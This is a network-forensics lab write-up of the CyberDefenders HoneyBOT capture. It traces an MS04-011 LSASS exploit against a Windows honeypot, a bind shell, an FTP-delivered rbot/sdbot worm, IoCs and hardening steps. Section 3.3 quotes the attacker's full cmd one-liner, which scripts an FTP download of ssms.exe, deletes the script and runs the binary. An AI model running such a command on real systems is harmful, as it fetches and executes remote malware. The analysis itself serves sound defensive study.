# Incident Response Report: CyberDefenders — HoneyBOT

| Field | Details |
| :--- | :--- |
| **Case ID** | CD-NET-HONEYBOT |
| **Platform** | CyberDefenders (Blue Team Lab) |
| **Category** | Network Forensics & Malware Traffic Analysis |
| **Evidence Source** | `HoneyBOT.pcap` (348 Packets / 5 TCP Conversations) |
| **Tools Used** | Wireshark, HxD, VirusTotal, IPInfo |
| **Severity** | Critical (Automated Worm Exploitation & Trojan Delivery) |

---

## 1. Executive Summary

Network packet capture analysis of `HoneyBOT.pcap` documented a rapid, automated 16-second intrusion against a Windows honeypot (`192.150.11.111`) originating from external IP **`98.114.205.102`** (Verizon Business residential Fios pool in Philadelphia, PA, USA).

The attacker targeted an exposed SMB service (TCP `445`) via anonymous IPC$ access to the `\lsarpc` named pipe, exploiting the legacy **LSASS buffer overflow vulnerability (`MS04-011` / `CVE-2003-0533`)** through a crafted `DsRoleUpgradeDownlevelServer` DCERPC request. The exploit injected a `0x99` XOR-encoded shellcode that resolved WinAPI functions via `kernel32.dll` and spawned a bind shell on TCP port **`1957`**. Within seconds, the attacker connected to port `1957`, scripted a non-interactive FTP download via port `8884` (with active FTP data transfer over port `1080`), and executed the payload **`ssms.exe`** (`155.00 KB`)—a confirmed **`trojan.rbot/sdbot`** botnet worm flagged by **65/70** antivirus engines on VirusTotal.

---

## 2. Investigation Workflow

1. **Macro Traffic Triage:** Reviewed `Statistics → Conversations (TCP)` in Wireshark to map all 5 TCP streams, identify attacker/victim endpoints, and establish the chronological attack kill chain.
2. **External IP Enrichment (OSINT):** Queried external source IP `98.114.205.102` via IPInfo to determine ISP attribution, ASN, reverse DNS, and geolocation.
3. **Exploit & Shellcode Analysis:** Filtered `smb` traffic in TCP Stream 1 to identify the targeted RPC interface (`\lsarpc`, `DSSETUP`), exported raw stream bytes, and identified shellcode encoding (`0x99`), bind port (`1957`), and API resolution (`kernel32.dll`).
4. **Post-Exploitation & Staging Reconstruction:** Followed TCP Stream 2 (`1957`) and Stream 3 (`8884`) to extract the attacker's shell commands and FTP transfer mechanics.
5. **Payload Carving & Threat Intelligence:** Extracted the binary payload transferred across TCP Stream 4 (TCP `2152 → 1080`) in `Raw` format, calculated its SHA-256 hash, and enriched it against VirusTotal.

---

## 3. Technical Walkthrough

### 3.1 Conversation Mapping & Attacker Attribution
Analysis of Wireshark TCP conversations revealed **5 distinct TCP streams** spanning **16.22 seconds** between attacker `98.114.205.102` and victim `192.150.11.111`:

| Stream ID | Source | Destination | Packets | Bytes | Role in Attack Chain |
| :--- | :--- | :--- | :---: | :---: | :--- |
| **0** | `98.114.205.102:1821` | `192.150.11.111:445` | 7 | 412 B | Initial SMB connectivity probe |
| **1** | `98.114.205.102:1828` | `192.150.11.111:445` | 31 | 7 kB | SMB/LSARPC `MS04-011` exploit + XOR shellcode |
| **2** | `98.114.205.102:1924` | `192.150.11.111:1957` | 12 | 817 B | Bind shell command execution (FTP script) |
| **3** | `192.150.11.111:36296` | `98.114.205.102:8884` | 27 | 2 kB | Outbound FTP control channel |
| **4** | `98.114.205.102:2152` | `192.150.11.111:1080` | 271 | 173 kB | Active FTP data channel delivering `ssms.exe` |

![Wireshark TCP Conversations Summary](./screenshots/03_tcp_conversations.png)

OSINT lookup of `98.114.205.102` identified it as a residential ISP address (likely another compromised host participating in automated worm scanning):
* **ISP / ASN:** Verizon Business (`AS701`)
* **Hostname:** `pool-98-114-205-102.phlapa.fios.verizon.net`
* **Location:** Philadelphia, PA 19102, United States (`98.114.0.0/16`)

![Attacker IP OSINT Attribution](./screenshots/02_attacker_ip_osint.png)

### 3.2 Initial Exploitation via SMB / DCERPC (`TCP Stream 1`)
Filtering for `smb` showed the exact exploitation sequence against TCP port `445`:
1. Protocol negotiation and null-session authentication (`NTLMSSP_AUTH`, `User: anonymous`).
2. Tree Connect to the administrative IPC share (`\\192.150.11.111\ipc$`).
3. Opening of named pipe **`\lsarpc`** (`FID: 0x4000`) and DCERPC bind to **`DSSETUP V0.0 (32bit NDR)`**.
4. Delivery of an oversized **`DsRoleUpgradeDownlevelServer`** request (Packet 33, `3208 bytes`), triggering the classic **MS04-011 (CVE-2003-0533)** LSASS stack buffer overflow.

![SMB and DCERPC Exploitation Sequence](./screenshots/05_smb_lsarpc_dssetup.png)

Analysis of the embedded x86 shellcode inside TCP Stream 1 revealed:
* **Encoding Key:** Single-byte XOR key **`0x99`**
* **In-Memory API Resolution:** Queries **`kernel32.dll`** to resolve required Win32 API addresses dynamically
* **Payload Behavior:** Opens a TCP bind shell listening on port **`1957`**

### 3.3 Post-Exploitation & Malware Delivery (`TCP Streams 2–4`)
In **TCP Stream 2**, the attacker connected directly to the newly opened bind shell (`192.150.11.111:1957`) and issued a chained one-liner to script a silent Windows FTP download, remove the temporary script (`o`), and launch the downloaded binary:

```cmd
echo open 0.0.0.0 8884 > o&echo user 1 1 >> o &echo get ssms.exe >> o &echo quit >> o &ftp -n -s:o &del /F /Q o &ssms.exe
```

![Bind Shell Command in TCP Stream 2](./screenshots/06_bindshell_ftp_stream2.png)

The victim subsequently initiated an outbound FTP control session to `98.114.205.102:8884` (**Stream 3**), while the attacker pushed `ssms.exe` over an active FTP data connection from port `2152` to victim port `1080` (**Stream 4** — misclassified as `Socks` by Wireshark's default port dissector). Transfer completed at `16.096s` (`FIN, ACK`), followed by `RST` packets tearing down the control channel at `16.219s`.

![Active FTP Data Transfer on Port 1080](./screenshots/01_ftp_data_stream_packets.png)

![TCP Stream Completion and Teardown](./screenshots/04_tcp_stream_teardown.png)

![FTP Control Channel RST Packets](./screenshots/07_ftp_control_rst.png)

### 3.4 Carved Malware Triage (`ssms.exe`)
Exporting **TCP Stream 4** as `Raw` bytes recovered the Windows PE executable `ssms.exe` (`155.00 KB`). Hash lookup on VirusTotal confirmed known botnet malware:
* **SHA-256:** `b14ccb3786af7553f7c251623499a7fe67974dde69d3dffd65733871cddf6b6d`
* **Detection Ratio:** **65 / 70** security vendors flagged as malicious
* **Threat Classification:** `trojan.rbot/sdbot` (Families: `rbot`, `sdbot`, `dfnq`; Categories: `trojan`, `worm`, `virus`)
* **Behavioral Tags:** `peexe`, `checks-user-input`, `overlay`, `detect-debug-environment`
* **First Submission (VirusTotal):** `2007-06-27 08:47:05 UTC`

![VirusTotal Detection for ssms.exe](./screenshots/08_virustotal_detection.png)

![VirusTotal Submission History](./screenshots/09_virustotal_history.png)

---

## 4. Indicators of Compromise (IoCs)

| Type | Indicator | Context / Significance |
| :--- | :--- | :--- |
| **IPv4** | `98.114.205.102` | External attacker / infected Verizon Fios host (`AS701`) |
| **IPv4** | `192.150.11.111` | Targeted internal Windows honeypot host |
| **TCP Ports** | `445`, `1957`, `8884`, `1080` | SMB exploit, bind shell, FTP control, FTP data transfer |
| **Filename** | `ssms.exe` | Delivered `rbot`/`sdbot` trojan worm executable (`155.00 KB`) |
| **SHA-256** | `b14ccb3786af7553f7c251623499a7fe67974dde69d3dffd65733871cddf6b6d` | Hash of carved `ssms.exe` payload (65/70 VT detections) |
| **RPC Pipe / Call** | `\lsarpc` / `DsRoleUpgradeDownlevelServer` | MS04-011 / CVE-2003-0533 exploitation vector |
| **Shellcode IoC** | XOR key `0x99`, bind port `1957`, `kernel32.dll` | Decoded stage-1 shellcode characteristics |

---

## 5. MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Observed Evidence |
| :--- | :--- | :--- | :--- |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed SMB/LSARPC service (`CVE-2003-0533`) |
| **Execution** | `T1059.003` | Command and Scripting Interpreter: Windows Command Shell | Execution of chained `cmd.exe` FTP script via bind shell on port `1957` |
| **Defense Evasion** | `T1027` | Obfuscated Files or Information | Shellcode encoded with single-byte XOR key `0x99` |
| **Defense Evasion** | `T1070.004` | Indicator Removal: File Deletion | Attacker deleted temporary FTP instruction file (`del /F /Q o`) |
| **Defense Evasion** | `T1497` | Virtualization/Sandbox Evasion | `ssms.exe` exhibits `detect-debug-environment` and `checks-user-input` behaviors |
| **Command and Control** | `T1105` | Ingress Tool Transfer | Non-interactive download of `ssms.exe` via `ftp -n -s:o` over ports `8884`/`1080` |
| **Lateral Movement** | `T1210` | Exploitation of Remote Services | Automated worm propagation targeting SMB/DCERPC (`MS04-011`) |

---

## 6. Remediation & Hardening

1. **Perimeter Segmentation:** Strictly block inbound and outbound **SMB (TCP 445 / 139)** at the network perimeter; never expose legacy Windows RPC/SMB services directly to the Internet.
2. **Disable Anonymous SMB Access:** Enforce SMB signing, disable SMBv1, and restrict anonymous IPC$ enumeration (`RestrictAnonymous` / `RestrictNullSessAccess`).
3. **IDS/IPS Signature Coverage:** Deploy Suricata/Snort rules alerting on oversized `DsRoleUpgradeDownlevelServer` DCERPC frames, unexpected bind shells on non-standard ports, and `ftp -n -s:` command patterns.
4. **Endpoint Containment & Egress Controls:** Isolate infected endpoints immediately, block known `rbot`/`sdbot` SHA-256 hashes via EDR, and restrict unapproved outbound FTP traffic on non-standard ports (`8884`).

---

## 7. Lessons Learned

* **Never Trust Protocol Labels Blindly:** Wireshark tagged TCP Stream 4 as `Socks` strictly because the destination port was `1080`. Correlating it with the FTP command in Stream 2 (`ftp -n -s:o`) and the control session in Stream 3 (`8884`) proved it was actually an active FTP binary transfer.
* **Always Export Payloads in `Raw` Mode:** Extracting streams in `Hex Dump` format outputs ASCII text offsets instead of executable binary bytes; switching to `Show as: Raw` is mandatory before hashing, carving PE files, or disassembling shellcode.
* **SOC Triage vs. Deep Reverse Engineering:** Combining network stream correlation with targeted shellcode triage (identifying XOR key `0x99`, port `1957`, and `kernel32.dll`) plus VirusTotal enrichment yields actionable IoCs rapidly without requiring full manual disassembly of the entire malware binary.
